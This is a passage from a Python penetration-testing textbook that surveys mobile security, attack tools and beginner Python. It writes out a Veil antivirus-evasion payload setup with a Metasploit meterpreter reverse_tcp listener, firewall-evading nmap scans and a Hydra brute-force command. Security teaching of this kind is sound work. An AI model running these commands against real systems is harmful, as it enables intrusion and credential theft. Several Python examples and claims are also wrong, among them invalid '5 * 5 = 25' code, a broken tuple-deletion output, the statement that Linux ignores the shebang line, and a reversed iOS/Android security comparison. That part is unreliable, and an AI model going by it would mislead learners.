NOTE: Wi-Fi attacks will be explained in more detail in Chapter 7, Attacking Wireless with Python.

[WPA3 encryption](#contents.xhtml_sc3_29a)

In January 2018, WPA3 was announced as a replacement for WPA2\. The new standards in WPA3 use 128-bit encryption for personal mode and 192-bit encryption for enterprises. It also uses Simultaneous Authentication of Equals (SAE), which replaces the PSK of WPA and WPA2\. WPA3 introduces new protection against brute force attacks, even if users have weak passwords, by using more robust password-based authentication. It limits the users’ authentication attempts, which is highly efficient against brute force attacks, even if you choose a weak password. Of course, WPA3 offers more security for protecting the public or open Wi-Fi networks and other security standards.

[Mobile application penetration testing](#contents.xhtml_sc3_30a)

The need for mobile applications is snowballing day after day due to the rapid development of smartphones. Meanwhile, criminals are abusing mobile applications to get access to corporate or government networks or steal users’ sensitive information or bank credentials. Not all mobile application developers care enough or have enough knowledge to secure their applications; that is why testing mobile applications is essential. Before we understand how to carry out mobile application assessments and find security holes, we need to get a closer look at how different mobile operating systems work.

[An overview of iOS](#contents.xhtml_sc3_31a)

iOS vulnerabilities are sold for millions of dollars in the black market for two reasons. Firstly, a significant number of rich and famous people, including businesspeople and politicians, currently use iPhones. Secondly, the iOS security mechanism is much better than other mobile OS, so finding a zero-day vulnerability is not easy. Let us look at the iOS security mechanisms. We would need an entire book on its own to cover every security feature that iOS has, but we will look at a few of the most important ones here.

First, each iOS device has a Unique Device Key (UID). The UID uses an acronym of Advanced Encryption Standard (AES)-256-bit key, which no software can read directly. For applications, iOS provides approval to run applications securely without affecting the system’s integrity. When it comes to the network, iOS provides secure authentication and encryption. It also provides data protection technology to provide a high level of encryption of the user’s data. Moreover, it has a key chain that is implemented as a single SQLite database stored on the file system. The iOS system has address space layout randomization (ASLR) protection to prevent code execution and sandboxing. The following figure shows the iOS architecture:

![](images/Figure_1.5.png)

Figure 1.5: iOS architecture

[An overview of Android](#contents.xhtml_sc3_32a)

Nowadays, Android is widely used in many smartphones, tablets, smart TVs, and digital cameras. Many people are focused on attacking the Android OS because of its widespread use. Almost every client nowadays produces applications, products, or services for both Android and iOS. There are fewer security features in iOS since Android is an open-source OS. The main security feature of Android is Android Application Package (APK) signing, which means that the application must be signed with a digital certificate. Sandboxing also exists on Android OS, and so do unique UIDs. Let us have a look at the Android architecture:

![](images/Figure_1.6.png)

Figure 1.6: Android architecture

As you can see, we have the applications that users install on their smartphones.

The next layer is the application framework which manages the functions of the smartphone voice call management and location-based services such as GPS.

The Android run-time consists of Java libraries and Dalvik VM, which enhance memory management.

The libraries include the kernel libraries and SQLite, which is a database for storing data.

Finally, we have the Linux kernel, which is the core of the Android OS.

[Client-side testing](#contents.xhtml_sc3_33a)

If the penetration testers want to access any functionality of the mobile application and the application data storage locations, he/she needs to root the smartphone, which means that the pen tester has root access to the device system code.

This allows them to install any software that cannot normally be installed. Jailbreak on IOS means you have root access to the mobile phone and access to all OS functionalities (and it is like Sudo or SU on Linux operating systems). When it comes to mobile application assessments, the pen testers should test both the client side and server side.

The client side tries to find vulnerabilities in the application itself (APK or iPhone Application Archive (IPA)) that can be exploited by user interaction, either remotely or physically. For example, the application might be storing sensitive data such as credentials without using any encryption; the application might be vulnerable to SQL injection or cross-site scripting, or it might accept any external certificate.

[Server-side testing](#contents.xhtml_sc3_34a)

In server-side testing, the penetration testers should test the communication between the application and the server side. As we know, the application should interact with the online server that takes data and news updates and authenticates users from it. They should find potential vulnerabilities in the communication, like insecure transfer of credentials over unencrypted communication. They should also test the web server itself and deal with normal web application penetration testing.

[Common mobile application VAPT tools](#contents.xhtml_sc3_35a)

The most used methodology by mobile application penetration testers is the Top 10 Open Web Application Security Project (OWASP), which covers both client and server-side testing in the application. Many tools are used to find security vulnerabilities in mobile applications, but we will have a quick look at the most common tools used by pen testers in this section.

As we can see, the following image displays the top 10 mobile application vulnerabilities:

![](images/Figure_1.7.png)

Figure 1.7: OWASP mobile top 10

The first thing the pen testers need to start the mobile application assessment is an emulator, which is a virtual machine for the Android system. This allows them to install applications with root access for IOS. The most famous Android emulator is Android Studio and Android Virtual Drive.

There is no emulator for iOS as it is not an open-source system, so you need to Jailbreak iPhone devices. Using root access or jailbreaking is very important for the static analysis of applications, as the pen tester can analyze how the application is behaving and how it stores its data. For example, the pen tester can test if the application stores the data and its database in cleartext or not.

There is also a tool called Android Debug Bridge (ADB) that works on Android and enables the tester to analyze every file on the application. Reverse engineering the application is also essential as it can tell the pen tester if the application is badly coded or not. It also indicates whether the application is likely to leak sensitive information such as internal server IPs or credentials. The best tool to do this is the Java Decompiler for APK applications.

Many other tools are available for testing mobile applications. The best virtual machine that gathers all the tools for testing Android is MobiSec. From my experience, most of the vulnerabilities that exist on Android also exist on the iOS version.

[Penetration testing tools](#contents.xhtml_sc2_36a)

The tools that will be discussed in this section are the most famous tools that are used during penetration testing assessments. Some of these tools will be discussed in more detail in the coming chapters, including how to use them with Python and how to create scripts that have similar functionality to these tools. The tools that will be discussed in this section are organized based on the penetration testing phases that we discussed previously.

[Recon and service identification tools](#contents.xhtml_sc3_37a)

Recon and service identification tools are used to identify the target open services and applications. These tools are used in the first phase of the penetration testing process to allow the pen tester to understand the target environment and identify the potential service that has vulnerabilities so that he/she can start focusing on them.

[Network mapper](#contents.xhtml_sc3_38a)

Network mapper (NMAP) ([https://nmap.org/](https://nmap.org/)) is one of the most powerful tools that are used by administrators and security professionals. It allows you to identify the statuses of ports and services on networks and applications. It also has scripts, the NMAP Scripting Engine (NSE), that can exploit different services. It is a good practice to scan your network or your application to find out which services are used and which services are not. NMAP may not be the fastest scanner tool, but it is the most accurate. It scans both TCP and UDP protocols. NMAP will be discussed in more detail in [Chapter 5](#ch05.xhtml), Python Network Modules and NMAP.

Execution example: nmap -PN -sS -sV –oA scan the results (IP or domain name):

*   -PN: Normally, NMAP determines the active hosts by using ping scan; so, we use –Pn to disable ping scan and treat all scanned hosts as active hosts.
*   -sS: Refers to the scan method. In this case, we are using the SYN scan. We will discuss other scan types in [Chapter 5](#ch05.xhtml), Python Network Modules and NMAP.
*   -sV: Identifies the scanned services.
*   -oA: Indicates that the scan results should be saved.

[Bypassing firewalls with NMAP](#contents.xhtml_sc4_39a)

Firewalls and intrusion prevention systems make it difficult for penetration testers to scan open ports, identify live services, and block scan packets. Therefore, NMAP comes with many methods to bypass firewalls. One of these methods is to fragment the packets, which is indicated by –f, which splits the TCP header packet into several packets to make it harder for firewalls to identify them. One alternative approach is to randomize the order of the target hosts using the flag "--randomize-hosts". This method is employed by penetration testers when scanning a complete range of hosts in a random sequence. You can also use mixed methods, such as nmap -PN -sS -sV -f --randomize-hosts 192.168.1.1/24. Many other methods can bypass firewalls; to find out more, check out the NMAP user manual.

[theHarvester](#contents.xhtml_sc3_40a)

theHarvester is one of the most used Open-Source Intelligence (OSINT) tools written in Python. It identifies and gathers all companies’ public emails from locations such as Google, LinkedIn, and PGP. This tool is very common for red teaming assessments when it comes to social engineering and phishing.

[Maltego](#contents.xhtml_sc3_41a)

Maltego is data mining software that collects all possible information for a domain and presents it in graphs for analysis. The types of data that are collected are emails, domains and sub-domains, IPs, people, DNS names, documents, and files. It is very useful for penetration testers to collect information about a specific target and to understand how the domain and sub-domains are connected, along with DNS names. It is also smart, as it is an (OSNIT) tool, and so it can be used for social engineer engagements.

[Netcat](#contents.xhtml_sc3_42a)

Netcat (NC) is one of the first port and service identification tools. It has many features that allow the penetration tester to identify both open and closed ports. It is also used to transfer files from host to host. When we send a payload to a target host, NC can also act as a listener waiting to establish the connection that is coming from our payload.

[Exploitation tools](#contents.xhtml_sc3_43a)

Exploitation tools are used to exploit the identified vulnerabilities in the system, network, or applications. They give the pen tester the ability to prove the existence of the vulnerabilities, which is proof of concept (POC).

[Metasploit](#contents.xhtml_sc4_44a)

Metasploit is the most famous complete exploitation framework written in Ruby. It was created by HD Moore in 2003 and is used by penetration testers and security professionals to test networks, systems, applications, the web, and Voice Over Internet Protocol (VOIP) vulnerabilities. The open-source framework project not only exploits unpatched vulnerabilities but also has anti-forensics and evasion tools. Besides, it can interact with other tools, such as NMAP.

The Metasploit framework consists of many components. The main interface is the MSFconsole, also known as the MSF CLI interface. This provides an all-in-one centralized console (a CLI) which allows for efficient access to all options that are available in the Metasploit framework. There are many components of Metasploit, as can be seen in the following figure:

![](images/Figure_1.8.png)

Figure 1.8: Metasploit architecture^([1](#ch01.xhtml_footnote-000))

The MSF modules are the following:

*   Auxiliary modules: These are the modules that carry out activities such as scanning, fuzzing, or sniffing. They do not give you a shell. They are helpful in penetration testing to test vulnerabilities without exploitation.
*   Exploit modules: These are the modules that carry out the exploitation of existing vulnerabilities and give the penetration testers access to the targeted system. There are two types of exploit modules:
    *   Server-side exploit modules: This, on the one hand, exploit a specific target, such as a service, run until completion, and then exit automatically.
    *   Client-side exploit modules: This, on the other hand, wait for incoming connections from the hosts as they connect. They almost always focus on the client side, such as web browsers or FTP clients.
*   Post modules: This is a part of exploits. These are modules that carry out escalation privileges and gather system information. They are useful after you gain system access.
*   Payload modules: These simply consist of code that runs remotely. There are two types of payloads:
    *   Inline (non-staged) payloads: These are single payloads that contain the full shellcode. The disadvantage of this type of payload is its size since it contains the full shell. An example of a non-staged payload code example is (windows/meterpreter_reverse_tcp).
    *   Stager payloads: These are payloads that set up a connection between the attacker and the target. The payload is divided into two parts: the stage and the stage. First, the attacker sends the exploit with the stager to the victim’s machine. Then, the stager downloads the stage and injects it into the memory. An example of a stager payload is: (windows/meterpreter/reverse_tcp).
        *   One technique that is commonly used by stager payload is reflective dynamic-link library (DLL) injection, which is injected into the running process in the victim’s machine.
        *   An example is Virtual Network Computing (VNC).
*   NOP modules: These contain dummy data to keep the payload sizes consistent.
*   Encoder modules: Encoder modules in Metasploit are used to encode or encrypt the payloads we create to be able to bypass IDS and anti-virus software’s in the target machine. We can create payloads and using encoders by using msfvenom, which is a combination between msfpayload and msfconsole, it creates different system shells and can encode the payload to bypass different security detection systems.

[Veil](#contents.xhtml_sc4_45a)

Veil is a Python framework that works with Metasploit. It creates payloads and shells that bypass anti-virus solutions by changing the signature of the created payloads. It has many encoding methods such as the well-known Advanced Encryption Standard (AES). It also can make random changes to the payload. It is similar to the polymorphic malware that changes as it moves from host to host. Veil is capable of converting payloads into executables using Pyinstaller or Py2Exe.

The following screenshot is an example of the Veil-Evasion tool interface:

![](images/Figure_1.9.png)

Figure 1.9: Veil-Evasion tool interface

We can install Veil-Evasion on Kali using the following commands:

apt-get -y install git

git clone https://github.com/Veil-Framework/Veil-Evasion.git

cd Veil-Evasion/

cd setup

setup.sh –c

When you select your generated payload, Veil will ask for your IP addresses (the attacker IP), and the port that is listening for the incoming connection:

> set LHOST 192.168.1.150

> set LPORT 33137

The next step is to open Metasploit:

sudo ./msfconsole

use exploit/multi/handler

set payload windows/meterpreter/reverse_tcp

set lport 33137

set 192.168.1.150

exploit –j

Once the listener is ready, you can drop the generated payload in your virtual operating system and return it to your listener. You should then have access to the targeted system. However, Veil and many other antivirus evasion tools are only effective for a certain amount of time. Real evasion happens when you can create your payload from scratch.

[Burp Suite](#contents.xhtml_sc4_46a)

Burp Suite is one of the best platforms and proxy intercepts that perform web application assessments. It has many functionalities that make life easier for penetration testers and application developers to find security holes within an application. It is the best platform to use if you are looking for business logic vulnerabilities that cannot be detected by normal scanners. Burp Suite comes with many features, including the following:

*   Spider: This crawls web applications and determines how applications work.
*   Scanner: This scans applications for known vulnerabilities.
*   Intruder: This function can perform automated attacks on web applications by generating malicious HTTP requests.
*   Repeater: This is a simple function that can be used to perform manual tests for an application.

You can manipulate or create custom web requests and see how the application responds to your request. We will find out more about the Burp Suite in [Chapter 9](#ch09.xhtml), Attack Web Applications with Python.

[SQLMAP](#contents.xhtml_sc4_47a)

SQLMAP is open-source software that exploits different database vulnerabilities like SQL-Injection. It allows you to inject code into these vulnerabilities. You also have the option to take over a database server by providing a shell to the attacker. SQLMAP comes with many features, such as a tamper which allows the attacker to encode their payload to bypass Web Application Firewalls (WAFs), and dump databases, users, passwords, and files. You can also use SQLMAP to escalate privileges inside the database server. SQLMAP comes with the option to interact with Metasploit and give the attacker a meterpreter shell.

[Social engineering toolkit](#contents.xhtml_sc4_48a)

Social engineering toolkit is an open-source framework written in Python, which provides many functions to exploit and attack human elements. It is the most used tool in social engineering assessment. It has many options, such as a spear-phishing attack which allows the attacker to create a phishing template. It also has a web cloning attack option; that means the attacker can clone any website and test human awareness. Another option is an SMS spoofing attack which allows you to send any SMS to any number. This is used extensively when it comes to physical assessments. The social engineering toolkit has many other options and methods to attack internet wireless and QR Code. It can also interact with Metasploit.

[Cracking tools](#contents.xhtml_sc4_49a)

Cracking tools are tools that are used to crack the passwords used for authentication. Cracking tools are also used by penetration testers to ensure password complexity.

[Hydra](#contents.xhtml_sc4_50a)

Hydra is a very famous tool that can conduct brute force attacks based on dictionaries. It supports over 40 services, including SSH, FTP, Telnet, VNC, and MYSQL. It has many features that are very useful for security researchers. It supports IPv6, and many platforms such as MAC, UNIX, and Windows. Kali Linux has a password list /usr/share/wordlists/rockyou.txt.gz, which can be used to crack service passwords.

An example of Hydra command:

hydra -t 2 -V -f -l admin -P rockyou.txt 192.168.25.138 ftp:

*   -t indicates that Hydra should submit two login attempts at the same time.
*   -V shows the verbosity of Hydra tasks.
*   -f makes Hydra quit if it finds a matching password.

Hydra is also capable of multi-tasking; you can use password lists to attack the username and the password at the same time.

[John the Ripper](#contents.xhtml_sc3_51a)

John the Ripper is an open software tool. It was developed by OpenWall projects. Its function is to crack passwords and identify the hash type. It is available for Windows, Linux, and MAC. John the Ripper can crack different software and system password hashes including MD5, Blowfish, Kerberos AFS, LM hash and MYSQL. It also has the option to be used in dictionary attacks that are based on word lists of strings that are encoded and compared with the output hash of the list. John the Ripper can also perform brute force attacks, which is trying many clear text passwords, but this mode can take a very long time unless the targeted password is simple.

The following is an example of running John against a hash file from within the John folder if the hashfile is located there:

./john hashfile

To run John with a word list, use the following command:

./john --wordlist=password_list hashfile

John the Ripper is very powerful when the penetration tester has access to certain systems or databases and collects some hashes that need to be cracked to escalate their privileges.

[Mimikatz and Incognito](#contents.xhtml_sc3_52a)

Mimikatz is an open-source tool that allows penetration testers to dump saved plain text passwords and hash windows inside Windows Local Security Authority Subsystem Service (LSASS), like NTLM_Hashes which is very useful for pen-testers when they gain access and want to escalate their privileges. It is built-in inside Metasploit.

Incognito works in the same way, but instead of stealing passwords and hashes, it steals Windows tokens to escalate privileges. Tokens are keys that are stored in Windows that prevent you from having to log in every time you access a service or a file. Incognito is also built-in with Metasploit.

[Responder](#contents.xhtml_sc3_53a)

There is a well-known tool in cybersecurity called Responder, which is often used in penetration testing and network security assessments. Responder is a LLMNR, NBT-NS, and MDNS poisoner that takes advantage of the way Windows resolves names in a network. It’s capable of responding to broadcast queries by pretending to be the service that is being requested, which allows it to intercept passwords or hash data transferred over the network. Responder can be a potent tool in the arsenal of a network security professional, used to identify and exploit vulnerabilities in network name resolution protocols. It can be downloaded from here [https://github.com/SpiderLabs/Responder](https://github.com/SpiderLabs/Responder)

[The basics of Python 3](#contents.xhtml_sc2_54a)

Before we start learning how to create Python scripts, there are a few concepts that we need to know about Python. Python allows penetration testers and programmers to save time by creating scripts that accelerate a job or task performance. This is necessary these days because we are facing highly dynamic environments and we often have solutions that need to be assessed constantly to ensure their effectiveness. Also, Python is useful if you want to edit your scripts and functions when facing changes in your environment rather than create new ones.

Bear in mind that to create a clean code, it is best to avoid having too many spaces in your lines. You should also comment on every section in your code so you can remember what your code does. This will make life easier for you if you want to add more functions.

[Differences between high-level and scripting languages](#contents.xhtml_sc3_55a)

The difference between scripting languages (such as Python, Ruby, or Perl) and high-level languages (aka compiled languages such as C, C++, or Java) is that compiled languages need a compiler to be able to run on the machine. They also run faster because they are converted to machine languages rather than scripting languages. Compilers analyze any errors in your code at once, unlike scripting languages which analyze code errors line by line. You can edit your code in scripting languages faster than in compiled languages as you do not need a compiler to run or test your edits. Scripting languages like Python are very useful because they contain many native libraries that help you to run tasks. Scripting code is portable, and you can run it in many locations if an interpreter is available. Also, scripting languages are easier to read and understand. Compiled languages are likely to require more lines than scripting languages to carry out the same function. The following table will show the brief the difference between high-level and scripting languages:

| Difference between high-level and scripting languages |
| High-level language | Scripting language |
| Need a compiler | No compiler needed |
| Editing code is slower | Editing code is faster |
| Less native libraries | Many native libraries |
| Run faster | Run slower |
| Harder to read and understand | Easier to read and understand |
| Many lines to run a task | Few lines to run a task |

Table 1.1: Difference between high-level and scripting languages

[Powerful Python](#contents.xhtml_sc3_56a)

As a penetration tester, you may face highly secure environments that prevent exploitation frameworks and hacking tools from being run. This is where Python comes in: It allows you to create scripts that can carry out the same functions as hacking tools. Nowadays, you will find that Python is already installed on many Linux, Windows, and MAC systems and that many web servers run Python as well. The Python interface allows the pen tester not only to test new code to execute new functions but also to import modules or other scripts as modules and use them to create very powerful tools.

There is always the question of what programming language to use in any context. The answer is: actually, any programming language you like. Many powerful tools have been written in compiled languages, such as Burp Suite or Cain and Abel. Choosing a language involves considering what the program will be used for. We are using Python here because it is very useful for IT security professionals during engagements when the purpose is to identify or attack networks or applications in a very short time and generate proof of concepts of the vulnerabilities.

[Difference between Python 2.X and Python 3.X](#contents.xhtml_sc3_57a)

Before starting any new project, you may be wondering whether to choose Python 2.x or Python 3.x. You can use either of them since they support the same libraries. Python 2.0 was founded in 2000 and the latest version, 2.7, was founded in 2014\. Now, most Python code you will see online is written using version 2.7\. On the other hand, Python 3 was released in 2008, and the latest version, 3.7, was released in 2018. Many developers nowadays are creating libraries that are compatible with Python 3.X, as Python 2.X libraries are not compatible with Python 3.X. While you can use Python 2.x libraries in Python 3.x, this is quite a hard task for professional Python programmers.

Python 3.X has improved its integer calculations. In Python 2.X, if you want to divide 7 by 2, the result would be 3\. If you want the exact result, you will have to write 7.0/2.0 = 3.5. In Python 3.X, you can simply write 7/2, and the result will be 3.5.

There are also small syntax changes. When using the print function, for example, in Python 2.X, you can print "Hello World!". In Python 3.X, however, you should put this between parentheses, as follows: ("Hello World").

Another difference is that Python 3.X stores strings as Unicode by default, unlike Python 2.x which requires the programmer to add u to the string to convert it to Unicode. This change is very useful for programmers since Unicode is more versatile than ASCII strings.

To conclude, if you want to start learning Python, we recommend that you start with Python 3.X, as many companies now are upgrading their environments to use Python 3.X.

[Table 1.2](#ch01.xhtml_tab1-2) will show the difference between Python 2.x and Python 3.x:

| Difference Between Python 2.x and Python 3.x |
| Python 2.X | Python 3.X |
| Not support Python 3.x libraries | Support Python 2 libraries |
| Integer calculations require using (.0) | Improved integer calculations |
| Old syntax | Syntax changes |
| Need a (U) to convert to Unicode | Stores strings as Unicode |

Table 1.2: Difference between Python2.x and Python3.x

Note: Most of this book will use Python 3.X. However, in some sections, we are going to use Python 2.X, as some libraries are not compatible with Python 3.X. Most scripts, however, will work in both versions.

[Setting up your environment](#contents.xhtml_sc3_58a)

You can download Python 3.X from [https://www.python.org/downloads/](https://www.python.org/downloads/) and install it on any operating system of your choice. In this book, we will use Linux. Python 2.X is already installed on most Linux operating systems; so, you just need to install the 3.X version. The interpreter will be installed by default along with the built-in libraries for other third-party packages. You can find third party packages on [http://pypi.python.org/pypi/](http://pypi.python.org/pypi/).

Note: Be aware of environmental variables; paths locations are very important for executing scripts. For example, the environmental variable being declared in Windows is as follows:

C:\Users\psycho\AppData\Local\Programs\Python\Python37-32

The following code snippet shows the environmental variable that is declared in Linux as we add the first line of our script. This line is ignored by Windows and Linux as it is a comment:

#!/usr/bin/python3

When you run your script, you do not need to mention the path; you just open the Terminal in Linux and run Python3 script.py or open the cmd in Windows and run the (script.py) script directly. If there are any future errors involving the operating system not identifying the correct path, then you must mention the environmental path.

In this chapter, we are going to learn the basics of Python by executing different scripts on every Python function or module so that you get used to Python in penetration testing. We are going to follow a basic method that executes the script without any selected target software to give us the expected results.

You may come across different Python editors, such as Eclipse + PyDev, Sublime Text, or Vi/ Vim. You can choose any of that you are comfortable with, or you can use the default IDLE. In Windows, you can find it here:

C:\Users\psycho\AppData\Local\Programs\Python\Python37-32/python.exe.

In Linux, you can find it in /usr/bin/python3. In this book, we are going to use Sublime Text, as it supports all operating systems.

[Setting up third-party libraries](#contents.xhtml_sc3_59a)

In this chapter, we will install third-party libraries, including the NMAP module. To do this, download the library from [https://pypi.org/ project/ python- nmap/](https://pypi.org/%20project/%20python-%20nmap/). If you are using Windows, just extract the zipped file and type setup.py install from the CMD and the library will be installed. For Linux, there are many ways in which you can do this. The easiest way to do this is to use the Python module provided through setup tools, by typing sudo easy install python-nmap. Alternatively, you can use pip by typing in the following command: sudo pip install python-nmap. Another option would be to download the library package and un-tar it as follows: tar -xzvf python-nmap-0.6.1.tar.gz. You can then use sudo python setup.py install to install the library.

[Your first Python script](#contents.xhtml_sc3_60a)

Like any other scripting language, our first script will aim at printing out a "Hello World!" message. We will save it using the .py extension. You can either use an interpreter or a text editor. We are going to put our first line as a comment by adding a # symbol: #!/usr/bin/Python3. Comments are very important as they make your code more understandable. We will enter our first line, which will be >>> print ("Hello World!") and save the script as (.py). We will then run the file. The complete script is as follows:

>>> #!/usr/bin/Python3

>>> print ("Hello World!")

Hello World!

If we want to print out a statement line below Hello World, we will use (\n) at the end of your first statement. This tells your script that there will be a new statement under the first one:

> #!/usr/bin/Python3

>>> print ("Hello World!\n")

>>> print ("My first Script")

Hello World!

My First Script

After executing our first script by calling (Python3 (script name), it will print out a Hello world statement in our terminal.

[Modules and imports](#contents.xhtml_sc3_61a)

As we mentioned before, modules are very important when you start a project with Python, as they allow you to import many functions out of built-in modules that are supported by Python. We will now start to import our third-party module to our previous "Hello World!" script. In this case, we want to present our statement on the screen in color, so we are going to use the third-party module Colorama 0.4.1\. We first need to download and install this module. After that, we call the module using import colorama.

This allows us to import all module functions by referencing them similar to a function. You can reference the module and the function within the module as module.function(). You can also import specific functions in the module (using colorama import Fore), which is better in some cases if you only want to use a specific function in the module to avoid using more space in memory. The code will look as follows:

#!/usr/bin/Python3

import colorama

from colorama import Fore, Back, Style

print (Fore.CYAN + "Hello World!\n")

print (Fore.GREEN + "My first Script")

![](images/Figure_1.10.png)

Figure 1.10: Hello World execution

As we can see in the first line ([Figure 1.10](#ch01.xhtml_fig1-10)), we imported the function. In the second line, we imported the specific color functions. Then, we added Fore.CYAN and + so the first statement was printed in cyan. We did the same in the second statement to print it in green. If we did not add Fore.GREEN in the second statement, the whole code would have been printed in cyan as no other colors were mentioned.

[The most common hacking libraries](#contents.xhtml_sc4_62a)

We mentioned the Colorama library as an example to learn how to import a module. There are many hacking libraries that penetration testers use to help understand the security of a network or web application. In this section, we are going to go through the main libraries that are frequently used by penetration testers:

*   Impacket: This is a third-party library that is used to craft and decode network packets. It includes support for higher-level network protocols such as NMB and SMB.
*   Python NMAP (libnmap): This is also a third-party library that automates or schedules nmap scans regularly and compares nmap scans to generate graphs.
*   Socket: This is a built-in library supported by Python. It is simply a low-level networking interface that is used in case of the need to perform any type of low-level connection (such as TCP or UDP). It can also be used to discover the statuses of ports and services in your networks and applications.
*   Scapy: This third-party library is very useful for penetration testers and network administrators as it is used to send, sniff, dissect, and forge network packets. It can be used interactively.
*   Requests/BeautifulSoup: This third-party library was developed to help IT security professionals understand the security in web applications. It is an elegant and simple HTTP library, built for human beings.
*   urllib3: The urllib3 module defines functions and classes that help in opening URLs. Those functions in urllib3 enable you to deal with digest authentication, redirection, cookies and have Proxy support for HTTP and SOCKS. It is a built-in library that is used for Python 2.X.

These libraries will be used in the next chapters. Before we start using them, we are going to look in detail at the basics of Python to create our script project.

[Python variables](#contents.xhtml_sc2_63a)

Variables are simply reserved memory locations to store values. This means that when you create a variable, you reserve some space in the memory to store that value. There are many types of variables, such as integers, real numbers, Booleans, strings, and tuples. Before we explore different Python variables, we need to start with Python indentation.

[Indentation in Python](#contents.xhtml_sc3_64a)

When we start any Python project, we need to think about the indentation to prevent any code errors. Indentation is the leading white space (including both spaces and tabs) at the beginning of a logical line. It is used in if statements, which will be discussed later in this chapter. When it comes to writing simple print statements, as we did previously, we do not use indentation.

[Numbers and math in Python 3](#contents.xhtml_sc3_65a)

Python numbers store numeric values such as integers, floating points, and complex numbers. They are defined as int, float, and complex. Python 3 no longer supports long integers which are integers that have unlimited length; while in Python 2.x, they are represented by long(). In Python 3, integers have an unlimited size and we no longer use long(); we just use int(). When you write your code, you can convert integers to floats and vice versa as Python has built-in methods that allow you to make this conversion easily.

Example code differentiating between integer, float, and complex numbers:

int = 20

float = 1.2

complex numbers = 66.j

You do not need to remember the number types as Python provides you with the ability to find out the number type by typing a number.

An example code showing simple math calculations using Python:

>>> 5 * 5 = 25

>>> 5/2 = 2.5

>>> 5/5 = 1.0

As we can see in Python, in the case of division it prints a float number. Any two integers will return a float number. In many cases, we convert value types to manipulate the value or do some calculations. If we need to convert an integer to a float, we type float (integer), such as >>>float(44). The result will be returned to 44.0. Alternatively, we can use float as (f) if we want to print the code, as follows:

>>>f = 44

>>>print (float (f) )

44.0

>>>

We can also convert floats to integers by using int(), which works similarly as float(). We can simply add a float inside int(), as follows:

>>>int(55.9)

55

We can also use the print function to print out the conversion, as follows:

>>>a = 55.3

>>>b = 34.5

>>>print(int(a))

>>>print(int(b))

This section has shown how easy it is to convert integers to floats and vice versa.

[Strings in Python 3](#contents.xhtml_sc3_66a)

Strings are a sequence of characters, sentences, or words. We store them in single quotes or double quotes; so 'Hello' is equal to "Hello". Both of these are strings and string functions that are represented as str(). You can either print the strings directly, or you can assign the string to a value and print that value, which will give you the same result:

![](images/Figure_1.11.png)

Figure 1.11: (Print Hello using str()))

There are three functions for strings. We can convert strings to either lower or upper case, and replace old strings with new strings. These functions are str.upper(), str.lower(), and replace (old, new), for example:

![](images/Figure_1.12.png)

Figure 1.12: Strings functions

When we are dealing with strings in our code, we sometimes must write some words that have apostrophes, such as it's. Python cannot understand the difference between apostrophes and single quotes; so, we need something called an escape character to tell Python that it is just an apostrophe and not a single quote. Of course, we can write the same word in double quotes, and we will not get an example:

![](images/Figure_1.13.png)

Figure 1.13: Using escape character

As we can see in [Figure 1.13](#ch01.xhtml_fig1-13) when we print word (It's) without using the escape character (\) it prints an invalid syntax error.

[String formatting operator](#contents.xhtml_sc3_67a)

In Python, we have what is called a string formatting operator, %, which is made for long strings and numbers. %s is assigned to strings and %d is assigned to numbers:

>> print ("My favorite programming language is %s. For me it\'s number %d!" % ('python',

1))

The output will be shown like this:

My favorite programming language is Python. for me it's number 1!

As we can see here, %s is replaced with the word python and %d is replaced with the number 1.

We just gave basic escape characters in that section, and we are going to learn more about escape characters when we start to create hacking scripts in the coming chapters.

[Slicing and lengths in Python 3](#contents.xhtml_sc3_68a)

Before we talk about slicing, we need to know how strings are indexed. Let us take the words python pro as an example:

P y t h o n p r o

0 1 2 3 4 5 6 7 8 9

In programming, letter counting or indexing starts from (0). As we can see in the preceding example, the letter p is numbered as 0 and the letter n is numbered as 5\. Space also counts.

You can find out the length of any string by typing the following:

>>> example = "python pro"

>>> print(len(example))

10

When we want to print out or replace a character in a string, we need to mention the word index number, as follows:

>>> example = "python pro"

>>> example [0]

'p'

If we want to print out a range of characters starting from the second character and ending with the sixth character, we can do as follows:

>>> print ("example[2:6]: ", example[2:6])

example[2:6]: thon

If we want to update the string, we can do the following:

>>>example = "python pro"

>print ( example[:7] + 'Programming')

python Programming

Here, we have used slicing. We escape the first seven characters, including space, and start changing the word pro to programming. If we want to change the first word, we can use the same method but the other way round: [7:]. You can play with slicing by adding code like -2, which indicates that the first two characters should be cut.

[Python 3 conversions](#contents.xhtml_sc3_69a)

We have learned so far how to convert from an integer to a float and vice versa. We are now going to learn how to convert strings to integers and vice versa. As we know, strings are represented as str(). If we have a number, let us say 30, and we want to convert it into a string, we can do this using str(30). Alternatively, we can put the number 30 between single quotes or double quotes, and this will print it out as a string:

>>> example = "python"

>>> number = 30

>>> print ("i love " + example + str(number ) + " Times")

i love python 30 Times

We can do the same to float numbers. If we put 55.223 inside str(), it will be converted to a string.

We can also convert strings to numbers, which is done using int():

>>> python = 5

>>> python3 = int(python)

>>> print (python3)

5

Converting is very useful in any Python project for printing results both during and after script execution.

[Lists in Python 3](#contents.xhtml_sc3_70a)

Lists are data structures that hold values separated by commas inside square brackets ([]). These values can either be strings or integers. It is easy to manipulate the data inside lists, as shown in the following example:

>>> example = ['python', 'is', 'number', 1]

>>> print (example)

['python', 'is', 'number', 1]

We can convert strings to lists using the str.split('') function:

>>> example = ['python', 'is', 'number', 1]

>>> print (example [-1])

1

>>> print (example [1])

Is

Python gives you the ability to append values at the end of lists using lst.append(42). You can also remove a value from a list by using example.pop(0):

>>> example.append("Hi")

>>> print (example)

['python', 'is', 'number', 1, 'Hi']

>>> example.pop(0)

'python'

>>> print (example)

['is', 'number', 1, 'Hi']

As you can see, we have added the word Hi at the end of our list. When you want to remove a value, you just mention the value number, remembering to start counting from 0.

[Tuples in Python 3](#contents.xhtml_sc3_71a)

Tuples are sequences of Python objects that are immutable. They are just like lists, but the difference is that you cannot edits tuples. Tuples also use parentheses, not square brackets:

>>> tuple = ('Python', 'World', 10, 20)

>>> tuple1 = ('Pro', 'Hit', 30, 40)

>>> print (tuple)

('Python', 'World', 10, 20)

We can access the values in a tuple in the same way as in a list: Using slicing and mentioning the index number. We can also update the tuple using the addition sign (+) or delete it using (del):

print ("tuple[0]: ", tuple1[2])

tuple[0]: 30

>>> tuple2 = tuple + tuple1

>>> print (tuple2)

('Python', 'World', 10, 20, 'Pro', 'Hit', 30, 40)

>>> del tuple

>>> print (tuple)

<class 'tuple'>

The preceding code shows how we can update tuple by using sign (+) and delete tuple using (del).

[Dictionaries in Python 3](#contents.xhtml_sc3_72a)

